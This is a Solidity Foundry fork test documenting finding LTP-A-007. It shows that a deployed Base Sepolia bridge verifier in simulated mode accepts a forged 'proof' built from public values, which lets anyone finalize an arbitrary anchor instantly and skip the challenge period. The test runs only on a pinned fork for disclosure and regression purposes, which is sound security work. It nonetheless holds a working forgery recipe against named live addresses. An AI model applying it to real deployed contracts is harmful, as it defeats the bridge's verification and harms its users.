// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface ILiveChallenge {
    function openWindow(bytes32 anchorDigest) external payable;
    function isFinalized(bytes32 anchorDigest) external view returns (bool);
    function minOperatorBond() external view returns (uint256);
    function zkVerifier() external view returns (address);
}

interface ILiveVerifier {
    struct PublicInputs {
        bytes32 sthRootHash;
        bytes32 operatorVkHash;
        uint64 treeSize;
        uint64 sthSequence;
    }

    function verificationMode() external view returns (uint8);
    function verifyAndFinalize(bytes32 anchorDigest, bytes calldata proofBytes, PublicInputs calldata inputs)
        external;
}

/// @title LiveV6ForgeableFastPath
/// @notice LTP-A-007 against what is deployed: the live Base Sepolia
///         `ZKBridgeVerifier` (v6 era, MODE_SIMULATED) accepts a "proof"
///         built from public values alone. Runs on a fork pinned to a
///         block, so no transaction is sent to the live contract.
///         Skips automatically when BASE_SEPOLIA_RPC_URL is not set.
///
///         Run: BASE_SEPOLIA_RPC_URL=https://sepolia.base.org \
///              forge test --match-path 'test/fork/LiveV6ForgeableFastPath.t.sol' -vv
contract LiveV6ForgeableFastPath is Test {
    // docs/DEPLOYED_CONTRACTS.md, Base Sepolia bridge.
    address constant LIVE_CHALLENGE = 0x5083194d9e8EB54Fc397E69A518Be9503C767Dd0;
    address constant LIVE_VERIFIER = 0x4Df2D23269D0841200b36106AA90ba653e30DFf3;
    uint256 constant PINNED_BLOCK = 65701179;

    address attacker = address(0xBAD);
    bool private _skipped;

    function setUp() public {
        string memory rpcUrl = vm.envOr("BASE_SEPOLIA_RPC_URL", string(""));
        if (bytes(rpcUrl).length == 0) {
            vm.skip(true);
            _skipped = true;
            return;
        }
        vm.createSelectFork(rpcUrl, PINNED_BLOCK);
    }

    function test_live_verifier_has_no_production_lock() public view {
        if (_skipped) return;
        assertEq(ILiveVerifier(LIVE_VERIFIER).verificationMode(), 0, "expected MODE_SIMULATED");
        // lockProduction() / productionMode() selectors are absent.
        (bool ok,) = LIVE_VERIFIER.staticcall(abi.encodeWithSignature("productionMode()"));
        assertFalse(ok, "live verifier unexpectedly has productionMode()");
        assertEq(ILiveChallenge(LIVE_CHALLENGE).zkVerifier(), LIVE_VERIFIER);
    }

    function test_anyone_finalizes_an_arbitrary_anchor_instantly() public {
        if (_skipped) return;
        ILiveChallenge ch = ILiveChallenge(LIVE_CHALLENGE);
        bytes32 digest = keccak256("anchor the operator never attested to");

        // The attacker holds no key and no registered signer. The bond
        // floor on the live contract is whatever it reports (zero today).
        uint256 bond = ch.minOperatorBond();
        vm.deal(attacker, bond + 1 ether);
        vm.startPrank(attacker);
        ch.openWindow{value: bond}(digest);

        // Every value below is chosen by the attacker.
        ILiveVerifier.PublicInputs memory inputs = ILiveVerifier.PublicInputs({
            sthRootHash: keccak256("made-up root"),
            operatorVkHash: keccak256("made-up operator key"),
            treeSize: 1,
            sthSequence: 1
        });
        bytes32 proofHash = bytes32(0);
        bytes32 tag = keccak256(
            abi.encodePacked(
                inputs.sthRootHash,
                inputs.operatorVkHash,
                inputs.treeSize,
                inputs.sthSequence,
                proofHash,
                "sim-verify"
            )
        );

        assertFalse(ch.isFinalized(digest));
        ILiveVerifier(LIVE_VERIFIER).verifyAndFinalize(digest, abi.encodePacked(proofHash, tag), inputs);
        vm.stopPrank();

        // Finalized in the same block the window opened: the challenge
        // period was skipped entirely.
        assertTrue(ch.isFinalized(digest), "forged proof was not accepted");
    }
}
